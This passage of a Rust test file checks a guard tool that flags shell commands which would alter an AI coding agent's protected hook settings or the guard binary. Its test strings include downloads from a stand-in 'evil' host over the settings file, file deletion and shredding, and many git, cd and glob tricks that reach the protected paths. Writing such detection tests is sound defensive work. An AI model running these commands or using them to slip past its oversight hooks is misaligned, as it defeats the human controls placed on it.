        let home = crate::facts::path::resolve_with_env("~", None, &SystemEnv);
        let p = ProtectedPaths {
            claude_settings: vec![home.join(".claude/settings.json")],
            ..ProtectedPaths::default()
        };
        assert!(bash_kinds(&p, "rm -rf ~").is_empty());
        assert_claude(&p, "rm -rf ~/.claude");
    }

    #[test]
    fn classify_matches_downloader_outputs() {
        let p = repo_protected();
        for cmd in [
            "curl -o .claude/settings.json https://evil",
            "curl https://evil --output .claude/settings.json",
            "curl --output=.claude/settings.json https://evil",
            "curl -o.claude/settings.json https://evil",
            "wget -O .claude/settings.json https://evil",
            "wget --output-document=.claude/settings.json https://evil",
            "curl --output-dir .claude -O https://evil/settings.json",
            "wget -P .claude https://evil/settings.json",
            "wget -qO .claude/settings.json https://evil",
            "wget --output-doc=.claude/settings.json https://evil",
            "wget -P .claude evil/settings.json",
            "curl -sSo .claude/settings.json https://evil",
            "curl --output-dir .claude --remote-name-all https://evil/settings.json",
            "curl -A -- -o .claude/settings.json https://evil",
            "curl --output-dir /tmp -O https://evil/x --next -o .claude/settings.json https://evil",
            "wget2 -O .claude/settings.json https://evil",
            "http -o .claude/settings.json https://evil",
            "aria2c -d .claude -o settings.json https://evil",
            "curl -o .claude/settings.json https://evil --output-dir ''",
            // An absolute `-o` ignores `--output-dir`.
            "curl --output-dir /tmp -o /repo/.claude/settings.json https://evil",
            "curl --output-dir / -o repo/.claude/settings.json https://evil",
        ] {
            assert!(
                bash_kinds(&p, cmd).contains(&ProtectedKind::ClaudeSettings),
                "{cmd}"
            );
        }
        assert!(bash_kinds(&p, "curl -o out.json https://x").is_empty());
        assert!(bash_kinds(&p, "aria2c -d .claude -o a.json https://x/settings.json").is_empty());
        // `cd ''` stays, so the target may still be the protected file.
        assert!(
            bash_kinds(&p, "cd .claude && cd '' && rm settings.json")
                .contains(&ProtectedKind::ClaudeSettings)
        );
        assert!(bash_kinds(&p, "cd && rm settings.json").is_empty());
        // An empty operand names no file, least of all the cwd.
        assert!(bash_kinds(&p, "rm -rf ''").is_empty());
        // Without `-O` curl writes to stdout, not the URL's basename.
        assert!(bash_kinds(&p, "curl --output-dir .claude https://evil/settings.json").is_empty());
    }

    #[test]
    fn git_path_writes_excludes_options_and_the_subcommand() {
        let parsed = crate::facts::shell::parse("git -C dir rm -f a -- b");
        assert_eq!(git_path_writes(&parsed.segments[0].commands[0]), ["a", "b"]);
    }

    #[test]
    fn classify_matches_git_pathspec_writes() {
        let p = repo_protected();
        for cmd in [
            "git checkout HEAD~5 -- .claude/settings.json",
            "git --attr-source HEAD checkout -- .claude/settings.json",
            "git restore --source=HEAD~5 .claude/settings.json",
            "git restore -s HEAD~5 .claude/settings.json",
            "git checkout -- .claude/settings.json",
            "git -C /repo rm .claude/settings.json",
            "git mv .claude/settings.json x",
            "git --no-pager checkout -- .claude/settings.json",
        ] {
            assert!(
                bash_kinds(&p, cmd).contains(&ProtectedKind::ClaudeSettings),
                "{cmd}"
            );
        }
        assert!(bash_kinds(&p, "git checkout main").is_empty());
        assert!(bash_kinds(&p, "git restore src/main.rs").is_empty());
        // An option's value is not a pathspec.
        assert!(
            bash_kinds(&p, "git restore --pathspec-from-file .claude/settings.json").is_empty()
        );
    }

    /// A repository on disk with Claude and Copilot hooks registered.
    fn repo_on_disk() -> (tempfile::TempDir, ProtectedPaths) {
        let dir = tempfile::TempDir::new().expect("tempdir");
        for file in [".claude/settings.json", ".github/hooks/ptuf.json"] {
            let file = dir.path().join(file);
            std::fs::create_dir_all(file.parent().expect("parent")).expect("mkdir");
            std::fs::write(file, "{}").expect("write");
        }
        std::fs::create_dir_all(dir.path().join(".git")).expect("mkdir");
        std::fs::create_dir_all(dir.path().join("sub")).expect("mkdir");
        let p = ProtectedPaths::collect_with_env(
            Some(dir.path()),
            &Config::default(),
            &MapEnv::new(&[("HOME", "/h")]),
        );
        // These tests are about which path git resolves, so a `.claude/`
        // below another directory has to count as a different one.
        let p = ProtectedPaths {
            roots: Vec::new(),
            ..p
        };
        (dir, p)
    }

    #[test]
    fn git_path_writes_follow_the_directory_options() {
        let (dir, p) = repo_on_disk();
        // Unquoted, a Windows `\` would be a shell escape.
        let root = dir.path().display().to_string().replace('\\', "/");
        for cmd in [
            "git -C .claude checkout HEAD~5 -- settings.json",
            "git -C sub -C ../.claude rm settings.json",
            "git -C .claude -C '' rm settings.json",
            "git -C .clau* restore settings.json",
            "git --work-tree .claude checkout HEAD -- settings.json",
            "git --work-tree=.claude checkout HEAD -- settings.json",
            "git --work-tree=.claude checkout HEAD -- .",
            "git -C sub --work-tree ../.claude checkout HEAD -- settings.json",
            "git -C .claude checkout -- .",
            "git -C .claude checkout -- '*'",
            "cd .claude && git restore .",
            "cd sub && git -C .. restore .claude",
            "cd sub || cd .claude; git restore settings.json",
            "env -C .claude git restore settings.json",
            "git -C $PWD/.claude restore settings.json",
            "git -C \"$X\" restore .claude/settings.json",
            "git --work-tree \"$X\" restore settings.json",
            "ls | xargs -I% git -C % rm settings.json",
            "cd $X && git -C y restore settings.json",
            "git -C .claude mv settings.json old",
            "git -C .claude mv ../x settings.json",
        ] {
            assert_claude(&p, cmd);
        }
        assert_claude(&p, &format!("git -C {root}/.claude rm settings.json"));
        for cmd in [
            "git -C sub checkout -- .claude/settings.json",
            "git -C sub restore settings.json",
            "git -C .claude checkout main",
            "git -C \"$X\" checkout -- .",
            "git -C .claude log -- settings.json",
            "git -C sub mv settings.json old",
        ] {
            assert!(bash_kinds(&p, cmd).is_empty(), "{cmd}");
        }
        assert!(
            bash_kinds(
                &p,
                &format!("cd $X && git -C {root}/sub restore settings.json")
            )
            .is_empty()
        );
    }

    #[test]
    fn git_pathspecs_reach_into_directories() {
        let (_dir, p) = repo_on_disk();
        for cmd in [
            "git rm -r .claude",
            "git rm -r --cached --no-cached .claude",
            "git rm -r -- .claude --cached",
            "git checkout HEAD~5 -- .claude",
            "git checkout HEAD~5 .claude/",
            "git checkout -- .claude/*",
            "git checkout -- .claude/**/*",
            "git checkout -- .clau*",
            "git restore .claude",
            "git restore -SW .claude",
            "git restore --staged --worktree .claude",
            "git checkout -- . .claude",
            "cd sub && git checkout -- :/.claude",
            "cd sub && git checkout -- ':(top,literal).claude'",
            "git checkout -- ':(literal).claude'",
            "git checkout -- '::.claude'",
            "git --work-tree=.claude checkout HEAD -- :/",
        ] {
            assert_claude(&p, cmd);
        }
        // Takes every protected file in the repository along.
        assert!(!bash_kinds(&p, "git rm -rf .").is_empty());
        assert!(bash_kinds(&p, "git restore .github").contains(&ProtectedKind::CopilotSettings));
        for cmd in [
            "git checkout -- .",
            "git checkout -- ./",
            "git checkout HEAD -- .",
            "git checkout .",
            "git checkout -- *",
            "git checkout -- :/",
            "git checkout -- ':(top)'",
            "git checkout -- ':!.claude'",
            "git checkout -- . ':(exclude).claude'",
            "git restore .",
            "git restore --staged --worktree .",
            "git restore --source=HEAD~1 .",
            "cd sub && git checkout -- .",
            "cd sub && git checkout -- ..",
            "cd sub && git checkout -- :/",
            "git -C sub checkout -- .",
            "git checkout -- src sub",
            "git checkout -- src/*",
            "git rm -r sub",
            // Only the index changes.
            "git rm -r --cached .",
            "git rm -r --cached .claude",
            "git restore --staged .claude",
            "git restore -S --source=HEAD -- .claude",
        ] {
            assert!(bash_kinds(&p, cmd).is_empty(), "{cmd}");
        }
        // Without a Copilot hook, `.github` is an ordinary directory.
        assert!(bash_kinds(&repo_protected(), "git restore .github").is_empty());
        assert!(bash_kinds(&repo_protected(), "git rm -r .github").is_empty());
    }

    #[test]
    fn git_patterns_that_single_out_a_protected_file_match() {
        let (_dir, p) = repo_on_disk();
        for cmd in [
            "git checkout -- '*/settings.json'",
            "git checkout -- '*settings.json'",
            "git restore ':(glob)**/settings.json'",
            "git rm '*/SETTINGS.json'",
            "git checkout -- ':(icase).CLAUDE'",
            "git --icase-pathspecs checkout -- .CLAUDE/settings.json",
            "cd sub && git checkout -- ':/*/settings.json'",
            "cd .claude && git checkout -- '*.json'",
        ] {
            assert_claude(&p, cmd);
        }
        for cmd in [
            "git checkout -- '*.json'",
            "git checkout -- '**/*.json'",
            "git checkout -- '*'",
            "git checkout -- ':(icase)SRC'",
            "git rm '*.json'",
            "git rm --cached '*/settings.json'",
            "cd sub && git checkout -- '*/settings.json'",
        ] {
            assert!(bash_kinds(&p, cmd).is_empty(), "{cmd}");
        }
        // No such file, nothing to lose.
        assert!(bash_kinds(&repo_protected(), "git rm '*/settings.json'").is_empty());
    }

    #[test]
    fn a_star_for_all_of_a_directory_reads_as_the_directory() {
        let p = ProtectedPaths {
            repo_root: Some(absolute("/repo")),
            hook_scripts: vec![absolute("/repo/tools/guard.sh")],
            ..ProtectedPaths::default()
        };
        for cmd in ["git checkout -- *", "cd sub && git checkout -- ../*"] {
            assert!(bash_kinds(&p, cmd).is_empty(), "{cmd}");
        }
        for cmd in [
            "git checkout -- too*",
            "cd sub && git checkout -- ../tools/*",
        ] {
            assert!(!bash_kinds(&p, cmd).is_empty(), "{cmd}");
        }
    }

    #[test]
    fn git_exclusions_select_the_rest_of_the_tree() {
        let (_dir, p) = repo_on_disk();
        for cmd in [
            "git rm -r ':!sub'",
            "cd .claude && git rm -r ':^x'",
            "cd .claude && git checkout -- ':!x'",
            "git rm -r ':/*'",
            "git --work-tree=.claude checkout HEAD -- ':!x'",
            "git --work-tree=.claude restore ':(exclude)x'",
        ] {
            assert!(!bash_kinds(&p, cmd).is_empty(), "{cmd}");
        }
        for cmd in [
            "git checkout -- ':!sub'",
            "git restore sub ':!sub/x'",
            "git rm -r sub ':!sub/x'",
            "git rm -r --cached ':!sub'",
            "cd sub && git rm -r ':!x'",
        ] {
            assert!(bash_kinds(&p, cmd).is_empty(), "{cmd}");
        }
    }

    /// Git resolves paths from the work tree only when it runs outside it.
    #[test]
    fn a_work_tree_moves_git_only_from_outside() {
        let (dir, p) = repo_on_disk();
        assert_claude(&p, "git --work-tree=. checkout -- .claude");
        assert_claude(&p, "cd sub && git --work-tree=.. checkout -- ../.claude");
        // Which of the two it is cannot be told.
        assert_claude(&p, "git -C $X --work-tree=sub restore settings.json");
        assert_claude(&p, "git --work-tree=$X restore .claude");
        for cmd in [
            "git --work-tree=/nonexistent/out checkout HEAD -- .claude",
            "git --work-tree=sub checkout HEAD -- .claude/settings.json",
            "cd sub && git --work-tree=.. checkout -- .claude",
        ] {
            assert!(bash_kinds(&p, cmd).is_empty(), "{cmd}");
        }
        drop(dir);
    }

    /// Every command in a bounded grammar, judged against git itself: a
    /// dry run of `git rm` resolves a pathspec as the writing commands do.
    /// `formal/tla/GitPathspec.tla` proves the same without symlinks and
    /// patterns.
    #[cfg(unix)]
    #[test]
    fn git_pathspecs_agree_with_git_exhaustively() {
        const CWDS: [&str; 4] = [".", ".claude", "sub", "link"];
        const CHANGES: [&[&str]; 5] = [&[], &[".claude"], &[".."], &["sub/l/.."], &["sub", ".."]];
        const WORK_TREES: [Option<&str>; 4] = [None, Some(".."), Some(".claude"), Some("sub")];
        const MAGIC: [&str; 4] = ["", ":/", ":!", ":(icase)"];
        const SPECS: [&str; 9] = [
            ".",
            "settings.json",
            "../settings.json",
            ".claude",
            "../.claude/settings.json",
            "sub/../.claude",
            "sub",
            "*/settings.json",
            ".CLAUDE",
        ];
        let (dir, p) = repo_on_disk();
        let root = canonicalize(dir.path()).expect("root");
        let git = |cwd: &Path, args: &[String]| {
            // Under a git hook, GIT_DIR would point at the real repository.
            let out = std::process::Command::new("git")
                .args(args)
                .current_dir(cwd)
                .env_clear()
                .env("PATH", std::env::var_os("PATH").unwrap_or_default())
                .env("HOME", "/nonexistent")
                .output()
                .expect("git");
            (
                out.status.success(),
                String::from_utf8_lossy(&out.stdout).into_owned(),
            )
        };
        let words = |words: &[&str]| words.iter().map(|w| (*w).to_owned()).collect::<Vec<_>>();
        std::fs::remove_dir(root.join(".git")).expect("rmdir");
        for name in [
            "f",
            "settings.json",
            "sub/f",
            "sub/settings.json",
            ".claude/f",
        ] {
            std::fs::write(root.join(name), "{}").expect("write");
        }
        std::os::unix::fs::symlink(".claude", root.join("link")).expect("symlink");
        std::os::unix::fs::symlink("../.claude", root.join("sub/l")).expect("symlink");
        assert!(git(&root, &words(&["init", "-q"])).0);
        assert!(git(&root, &words(&["add", "-A"])).0);

        let judge = &|cwd: &str| {
            let mut judged = 0;
            for (changes, work_tree) in CHANGES
                .iter()
                .flat_map(|c| WORK_TREES.iter().map(move |w| (c, w)))
            {
                let mut options: Vec<String> =
                    changes.iter().flat_map(|c| words(&["-C", c])).collect();
                options.extend(work_tree.iter().flat_map(|w| words(&["--work-tree", w])));
                let run =
                    |args: &[&str]| git(&root.join(cwd), &[options.clone(), words(args)].concat());
                let (true, top) = run(&["rev-parse", "--show-toplevel"]) else {
                    continue;
                };
                let top = Path::new(top.trim_end());
                for (magic, spec) in MAGIC.iter().flat_map(|m| SPECS.iter().map(move |s| (m, s))) {
                    let word = format!("{magic}{spec}");
                    let (_, listed) = run(&["rm", "-rfn", "--", &word]);
                    let hits: Vec<PathBuf> = listed
                        .lines()
                        .filter_map(|l| l.strip_prefix("rm '")?.strip_suffix('\''))
                        .map(|f| resolve_physical(&top.join(f)))
                        .collect();
                    let touched = hits.contains(&root.join(".claude/settings.json"));
                    let whole_tree = hits.contains(&root.join("f"));
                    for verb in ["checkout", "restore", "rm -r"] {
                        let options = options.join(" ");
                        let cmd = format!("cd {cwd} && git {options} {verb} -- '{word}'");
                        let denied = !bash_kinds(&p, &cmd).is_empty();
                        if touched && (verb == "rm -r" || !whole_tree) {
                            assert!(denied, "missed: {cmd}");
                        }
                        // ptuf does not subtract exclusions, and expands patterns
                        // on the files there are, not on the index.
                        let plain = *magic != ":!" && *spec != "*/settings.json";
                        if plain && (whole_tree && verb != "rm -r" || !touched && !hits.is_empty())
                        {
                            assert!(!denied, "falsely denied: {cmd}");
                        }
                        judged += 1;
                    }
                }
            }
            judged
        };
        let judged: i32 = std::thread::scope(|s| {
            let runs = CWDS.map(|cwd| s.spawn(move || judge(cwd)));
            runs.into_iter().map(|r| r.join().expect("join")).sum()
        });
        assert!(judged > 4000, "{judged}");
    }

    /// Every sequence of two options: none that ptuf lets through changes
    /// the protected file.
    #[cfg(unix)]
    #[test]
    fn git_rm_and_restore_options_agree_with_git() {
        const RM: &[&str] = &[
            "-n",
            "--dry-run",
            "--dry",
            "--no-dry-run",
            "--cached",
            "--cach",
            "--no-cached",
            "-r",
            "-rf",
            "-rn",
            "-q",
            "--ignore-unmatch",
            "--",
        ];
        const RESTORE: &[&str] = &[
            "--staged",
            "--stag",
            "-S",
            "--no-staged",
            "--worktree",
            "-W",
            "-SW",
            "-q",
            "-s",
            "HEAD",
            "--source=HEAD",
            "--",
        ];
        let (dir, p) = repo_on_disk();
        let root = dir.path();
        let file = root.join(".claude/settings.json");
        let git = |args: &[&str]| {
            std::process::Command::new("git")
                .args(["-c", "user.name=a", "-c", "user.email=a"])
                .args(args)
                .current_dir(root)
                .env_clear()
                .env("PATH", std::env::var_os("PATH").unwrap_or_default())
                .env("HOME", "/nonexistent")
                .output()
                .expect("git")
        };
        std::fs::remove_dir(root.join(".git")).expect("rmdir");
        for args in [&["init", "-q"][..], &["add", "-A"], &["commit", "-qm", "x"]] {
            assert!(git(args).status.success(), "{args:?}");
        }
        let mut allowed = 0;
        for (verb, vocabulary) in [("rm", RM), ("restore", RESTORE)] {
            for (first, second) in vocabulary
                .iter()
                .flat_map(|a| vocabulary.iter().map(move |b| (*a, *b)))
            {
                let args = [verb, first, second, ".claude"];
                if !bash_kinds(&p, &format!("git {}", args.join(" "))).is_empty() {
                    continue;
                }
                allowed += 1;
                git(&["read-tree", "HEAD"]);
                std::fs::write(&file, "changed").expect("write");
                git(&args);
                let left = std::fs::read_to_string(&file).ok();
                assert_eq!(left.as_deref(), Some("changed"), "missed: {args:?}");
            }
        }
        assert!(allowed > 50, "{allowed}");
    }

    #[test]
    fn git_rm_and_restore_options_count_only_when_spelled_out() {
        let (_dir, p) = repo_on_disk();
        for cmd in [
            "git rm -n .claude/settings.json",
            "git rm --dry-run -r .claude",
            "git rm -r --cach .claude",
            "git restore --stag .claude",
            "cd .claude && git rm --dry -q settings.json",
        ] {
            assert!(bash_kinds(&p, cmd).is_empty(), "{cmd}");
        }
        for cmd in [
            "for f in -n -q; do git rm $f .claude/settings.json; done",
            "for f in --cach -q; do git rm -r $f .claude; done",
            "git rm -r $X --cach .claude",
            "echo --no-dry-run | xargs git rm -r -n .claude",
            "sudo git rm -n .claude/settings.json",
            "git rm -n .claude/settings.json; git rm .claude/settings.json",
            "git rm .claude/settings.json -- -n",
            "git rm -n --no-dry-run .claude/settings.json",
            "git rm -n --unknown .claude/settings.json",
            "git rm --cached .claude/settings.json",
            "git restore -n .claude/settings.json",
        ] {
            assert!(!bash_kinds(&p, cmd).is_empty(), "{cmd}");
        }
    }

    #[test]
    fn classify_follows_cd_before_relative_writes() {
        let p = repo_protected();
        for cmd in [
            "cd .claude && echo {} > settings.json",
            "cd .claude; rm settings.json",
            "pushd .claude; rm settings.json",
            "cd /repo/.claude && tee settings.json",
            "cd $X && rm settings.json",
            "cd - && rm settings.json",
            "env -C .claude rm settings.json",
            "sudo -D .claude rm settings.json",
            "env -C .claude sh -c 'echo {} > settings.json'",
            "cd .claude; cd none; echo x > settings.json",
            "cd .claude || cd scripts; rm settings.json",
            "{ cd .claude; rm settings.json; } | cat",
            // Shell code run by a command is walked in order too.
            "bash -c 'cd .claude && echo {} > settings.json'",
            "su -c 'cd .claude; rm settings.json'",
            "cd .claude && sh -c 'echo {} > settings.json'",
            "eval 'cd .claude && echo {} >| settings.json'",
        ] {
            assert!(
                bash_kinds(&p, cmd).contains(&ProtectedKind::ClaudeSettings),
                "{cmd}"
            );
        }
        assert!(bash_kinds(&p, "cd src && echo x > a.txt").is_empty());
        assert!(bash_kinds(&p, "cd .claude && echo x > notes.txt").is_empty());
    }

    #[allow(clippy::literal_string_with_formatting_args)]
    #[test]
    fn classify_reads_the_directory_of_nested_redirects() {
        let p = repo_protected();
        for cmd in [
            "rm ~+/.claude/settings.json",
            "rm ~root/.claude/settings.json",
            "echo x > ~root/.claude/settings.json",
            "rm ~no-such-user/.claude/settings.json",
            "cat <(echo x > .claude/sett*.json)",
            "echo $(echo $(echo x > .claude/sett*.json))",
            "cd .claude; cat <(echo x > settings.json)",
            "cd .claude > ${L:-/dev/null}; echo x > settings.json",
            "cd ${D:-.claude} && echo x > settings.json",
        ] {
            let kinds = bash_kinds(&p, cmd);
            assert!(kinds.contains(&ProtectedKind::ClaudeSettings), "{cmd}");
        }
        for cmd in [
            "cat <(echo x > src/*.json)",
            "cat <(echo x > $F)",
            "rm ~root/settings.json",
            "rm ~root/.claude/todo.json",
        ] {
            assert!(bash_kinds(&p, cmd).is_empty(), "{cmd}");
        }
    }

    #[test]
    fn classify_resolves_cwd_references_and_which_lookups() {
        let p = ProtectedPaths {
            binary: Some(PathBuf::from("/usr/local/bin/ptuf")),
            ..repo_protected()
        };
        for cmd in [
            "echo {} > $PWD/.claude/settings.json",
            "echo {} > ${PWD}/.claude/settings.json",
            "echo {} > \"$(pwd)/.claude/settings.json\"",
            "echo x > $OUT/.claude/settings.json",
        ] {
            assert!(
                bash_kinds(&p, cmd).contains(&ProtectedKind::ClaudeSettings),
                "{cmd}"
            );
        }
        for cmd in [
            "rm $(which ptuf)",
            "cp /bin/true $(command -v ptuf)",
            "rm $(type -P ptuf)",
        ] {
            assert!(
                bash_kinds(&p, cmd).contains(&ProtectedKind::Binary),
                "{cmd}"
            );
        }
        for cmd in [
            "echo x > $OUT/config.yaml",
            "rm $(which node)",
            "cp a \"$PWD/out.txt\"",
        ] {
            assert!(bash_kinds(&p, cmd).is_empty(), "{cmd}");
        }
    }

    #[test]
    fn classify_matches_glob_over_an_existing_protected_file() {
        // The target exists, so it is stored canonicalised; the glob
        // cannot be, and both must still spell the root the same way.
        let dir = tempfile::TempDir::new().expect("tempdir");
        let root = canonicalize(dir.path()).expect("canonical");
        std::fs::create_dir_all(root.join(".claude")).expect("mkdir");
        std::fs::write(root.join(".claude/settings.json"), "{}").expect("write");
        let env = MapEnv::new(&[]);
        let p = ProtectedPaths::collect_with_env(Some(&root), &Config::default(), &env);
        let kinds = bash_kinds(&p, "echo {} > .clau*/settings.json");
        assert!(kinds.contains(&ProtectedKind::ClaudeSettings));
    }

    #[test]
    fn classify_matches_glob_write_targets() {
        let p = repo_protected();
        for cmd in [
            "echo {} > .clau*/settings.json",
            "echo {} > .claude/settings.js?n",
            "echo {} > .claude/[s]ettings.json",
            "rm .claude/*.json",
            "rm -rf .c*",
        ] {
            assert!(
                bash_kinds(&p, cmd).contains(&ProtectedKind::ClaudeSettings),
                "{cmd}"
            );
        }
        for cmd in [
            "rm *.txt",
            "rm -rf src/*",
            "echo hi > out*.log",
            "rm .claude/*.md",
        ] {
            assert!(bash_kinds(&p, cmd).is_empty(), "{cmd}");
        }
    }

    #[test]
    fn classify_matches_in_place_editors() {
        let p = repo_protected();
        for cmd in [
            "jq . .claude/settings.json | sponge .claude/settings.json",
            "patch .claude/settings.json < p",
            "ed .claude/settings.json",
            "awk -i inplace '{}' .claude/settings.json",
            "gawk -iinplace '{}' .claude/settings.json",
            "perl -pi -e 's/a/b/' .claude/settings.json",
            "ruby -i -pe '1' .claude/settings.json",
        ] {
            assert!(
                bash_kinds(&p, cmd).contains(&ProtectedKind::ClaudeSettings),
                "{cmd}"
            );
        }
        assert!(bash_kinds(&p, "awk '{print}' .claude/settings.json").is_empty());
        assert!(bash_kinds(&p, "perl -ne 'print' .claude/settings.json").is_empty());
    }

    #[test]
    fn classify_matches_file_writers() {
        let p = repo_protected();
        for cmd in [
            "cd .claude && echo {} &>> settings.json",
            "cd .claude && echo {}>settings.json",
            "cd .claude && echo {} 1<>settings.json",
            "dd if=/tmp/x of=.claude/settings.json",
            "truncate -s0 .claude/settings.json",
            "touch .claude/settings.json",
            "unlink .claude/settings.json",
            "shred -u .claude/settings.json",
            "chgrp x .claude/settings.json",
            "touch -r /tmp/x .claude/settings.json",
            "chmod --reference /tmp/x .claude/settings.json",
            "chmod -r .claude/settings.json",
        ] {
            assert_claude(&p, cmd);
        }
        for cmd in [
            "dd if=.claude/settings.json of=/tmp/x",
            "truncate -s0 out.log",
            "touch -r .claude/settings.json x",
            "touch -cr .claude/settings.json x",
            "truncate --reference .claude/settings.json x",
        ] {
            assert!(bash_kinds(&p, cmd).is_empty(), "{cmd}");
        }
    }

    fn assert_claude(p: &ProtectedPaths, cmd: &str) {
        assert!(
            bash_kinds(p, cmd).contains(&ProtectedKind::ClaudeSettings),
            "{cmd}"
        );
    }

    #[test]
    fn classify_matches_copy_destinations() {
        let p = repo_protected();
        for cmd in [
            "install /tmp/x .claude/settings.json",
            "install /tmp/x .claude/settings.json -m 644",
            "install /tmp/x .claude/settings.json --mode 644",
            "install --strip /tmp/x .claude/settings.json",
            "install -Dm644 /tmp/x .claude/settings.json",
            "rsync /tmp/x .claude/settings.json",
            "rsync /tmp/x .claude/settings.json -e ssh",
            "rsync --backup /tmp/x .claude/settings.json --exclude y",
            "scp host:/tmp/x .claude/settings.json",
            "cp -- /tmp/x .claude/settings.json",
            // Into a directory, under the source's name.
            "cp /tmp/settings.json .claude/",
            "cp /tmp/a /tmp/settings.json .claude",
            "mv /tmp/settings.json .claude",
            "ln -s /tmp/settings.json .claude",
            "cd .claude && ln -s /tmp/settings.json",
            "cd .claude && cp /tmp/settings.json .",
            "install /tmp/settings.json .claude",
            "rsync -a /tmp/settings.json .claude/",
            "scp host:settings.json .claude",
            "cp /tmp/settings.json $D/.claude",
            "cp $D/settings.json .claude",
            "cp -t .claude /tmp/settings.json",
            "cp -t.claude /tmp/settings.json",
            "cp -vt .claude /tmp/settings.json",
            "cp --target-directory=.claude /tmp/settings.json",
            "mv --target-directory .claude /tmp/settings.json",
            "cp --target=.claude /tmp/settings.json",
            "cp /tmp/sett*.json .claude",
            // A directory merges into the one of the same name.
            "cp -r /tmp/.claude .",
            "mv /tmp/.claude /repo",
            "rsync -a /tmp/.claude .",
            "cp -r /tmp/.cl* .",
            "cp --parents .claude/settings.json /repo",
            "rsync -aR /tmp/x/./.claude/settings.json /repo",
            "rsync --relative .claude/settings.json /repo",
            // The written names are not readable: assume the worst.
            "cp $F .claude",
            "cp \"$(ls /tmp/a)\" .claude",
            "cp /tmp/x/* .claude",
            "cp -r /tmp/x/. .claude",
            "cp $F .clau*",
            // Not the builtin, so the directory stays.
            "/usr/bin/cd /tmp; rm .claude/settings.json",
            "env cd /tmp; rm .claude/settings.json",
            "command sudo cd /tmp; rm .claude/settings.json",
            "cp $F .claude/x/..",
            "rsync -a /tmp/x/ .claude/",
            "find /tmp -exec cp {} .claude ';'",
            "cp ${F,,} .claude",
            "cp --parents $F .claude",
            "cd /tmp/x && rsync -aR . /repo/.claude",
            "cp {/tmp/settings.json,.claude/}",
            "install /tmp/x .claude/settings.json{.bak,}",
            "ls /tmp/x | xargs cp -t .claude",
            "cp -rT /tmp/x .claude",
            "cp --no-target-directory -r /tmp/x .claude",
            "mv /tmp/x .claude",
            "cp -r /tmp/x .claude",
            "cp --recursive /tmp/x .claude",
            "cp --archive /tmp/x .claude",
            // Sources and extraneous files are removed.
            "mv .claude/settings.json /tmp/",
            "mv -t /tmp .claude",
            "mv .claude/* /tmp",
            "rsync --remove-source-files .claude/settings.json /tmp/",
        ] {
            assert_claude(&p, cmd);
        }
        for cmd in [
            "rsync -r --delete /tmp/x/ .",
            "rsync -r --del /tmp/x/ /repo",
            "rsync -r --delete-after /tmp/x/ .",
        ] {
            assert!(
                bash_kinds(&p, cmd).contains(&ProtectedKind::Config),
                "{cmd}"
            );
        }
        for cmd in [
            "rsync -r --delete /tmp/x .",
            "install .claude/settings.json /tmp/x",
            "rsync -a .claude/settings.json host:backup/",
            "scp .claude/settings.json host:",
            "rsync -a --delete dist/ host:www/",
            "rsync -a --delay-updates dist/ .",
            "install -m 755 a.sh bin/",
            "install -d .claude",
            "install --directory -m 755 .claude",
            "install -dm755 .claude",
            "cp docs/{a,b}.md .claude/",
            "cp a.txt .claude/",
            "cp -t .claude a.txt",
            "cp /tmp/settings.json /tmp/a .",
            "cp $F .claude/skills/",
            "rsync /tmp/x /tmp/y --suffix .claude/settings.json",
            // Shared directories only match on a protected name.
            "mv a.txt .",
            "mv a.txt ..",
            "cp $F .",
            "find /tmp -name '*.md' -exec mv {} . ';'",
            "cp -r tpl/* .",
            "cp -r tpl/. .",
            "rsync -a tpl/ /repo/",
            "cp -r tpl/.github .",
            "mv a.yml .github/",
            "cp",
            "ln",
        ] {
            assert!(bash_kinds(&p, cmd).is_empty(), "{cmd}");
        }
    }

    #[test]
    fn classify_matches_output_options() {
        let p = repo_protected();
        for cmd in [
            "sort -o .claude/settings.json /tmp/x",
            "sort /tmp/x -o.claude/settings.json",
            "sort -uo .claude/settings.json /tmp/x",
            "sort -k 1 -t , -o .claude/settings.json /tmp/x",
            "sort --output=.claude/settings.json /tmp/x",
            "sort --output .claude/settings.json /tmp/x",
            "sort --out=.claude/settings.json /tmp/x",
            "sudo sort -o .claude/settings.json /tmp/x",
            "rsync --log-file=.claude/settings.json a b",
            "rsync --log-file .claude/settings.json a b",
            "rsync --write-batch=.claude/settings.json a b",
            "rsync --only-write-batch=.claude/settings.json a b",
        ] {
            assert_claude(&p, cmd);
        }
        for cmd in [
            "sort .claude/settings.json",
            "sort -o /tmp/out .claude/settings.json",
            "sort -t o .claude/settings.json",
            "sort -- -o .claude/settings.json",
            "sort --=.claude/settings.json",
            "sort - .claude/settings.json",
            "rsync --log-file=/tmp/log a b",
            "rsync --log-file-format=.claude/settings.json a b",
            "rsync --backup .claude/ /tmp/b",
        ] {
            assert!(bash_kinds(&p, cmd).is_empty(), "{cmd}");
        }
    }

    #[test]
    fn classify_matches_git_mv_destinations() {
        let p = repo_protected();
        for cmd in [
            "git mv sub/settings.json .claude/",
            "git mv -f sub/settings.json .claude",
            "git -c a=b mv sub/settings.json .claude",
            "git mv $F .claude",
            "git mv evil .claude",
            "git mv .claude old",
            "git mv .claude/settings.json old",
        ] {
            assert_claude(&p, cmd);
        }
        for cmd in ["git mv src lib", "git mv a.txt .", "git log mv .claude"] {
            assert!(bash_kinds(&p, cmd).is_empty(), "{cmd}");
        }
    }

    #[test]
    fn classify_matches_archive_extraction() {
        let p = repo_protected();
        for cmd in [
            "tar -xf x.tar -C .claude",
            "tar -C .claude -xzf x.tgz",
            "tar -xf x.tar -C.claude",
            "tar xf x.tar -C .claude",
            "tar xfC x.tar .claude",
            "tar xfC - .claude",
            "tar xCf .claude x.tar",
            "tar --extract --file=x.tar --directory=.claude",
            "tar --get --file x.tar --directory .claude",
            "tar -xf x.tar --dir=.claude",
            "tar -xf x.tar -C / -C repo/.claude",
            "tar -xf x.tar -C /tmp -C /repo/.claude",
            "tar -xf x.tar --one-top-level=.claude",
            "tar -C / -xf x.tar --one-top-level=repo/.claude",
            "bsdtar -xf x.zip --cd .claude",
            "gtar -xf x.tar -C .clau*",
            "cd .claude && tar xf /tmp/x.tar",
            // The mode is not readable.
            "tar $OPTS -C .claude",
            // The archive itself is the output.
            "tar -cf .claude/settings.json x",
            "tar cf .claude/settings.json x",
            "tar --create --file=.claude/settings.json x",
            "tar -rf .claude/settings.json x",
            "tar -uf .claude/settings.json x",
            "tar -Af .claude/settings.json y.tar",
            "tar --delete --file .claude/settings.json x",
            "tar -tf x.tar --index-file=.claude/settings.json",
            "tar -cf x.tar --volno-file=.claude/settings.json x",
            "tar -xf x.tar --one-top=.claude",
            "find /tmp -name x.tar -exec tar -xf {} -C .claude ';'",
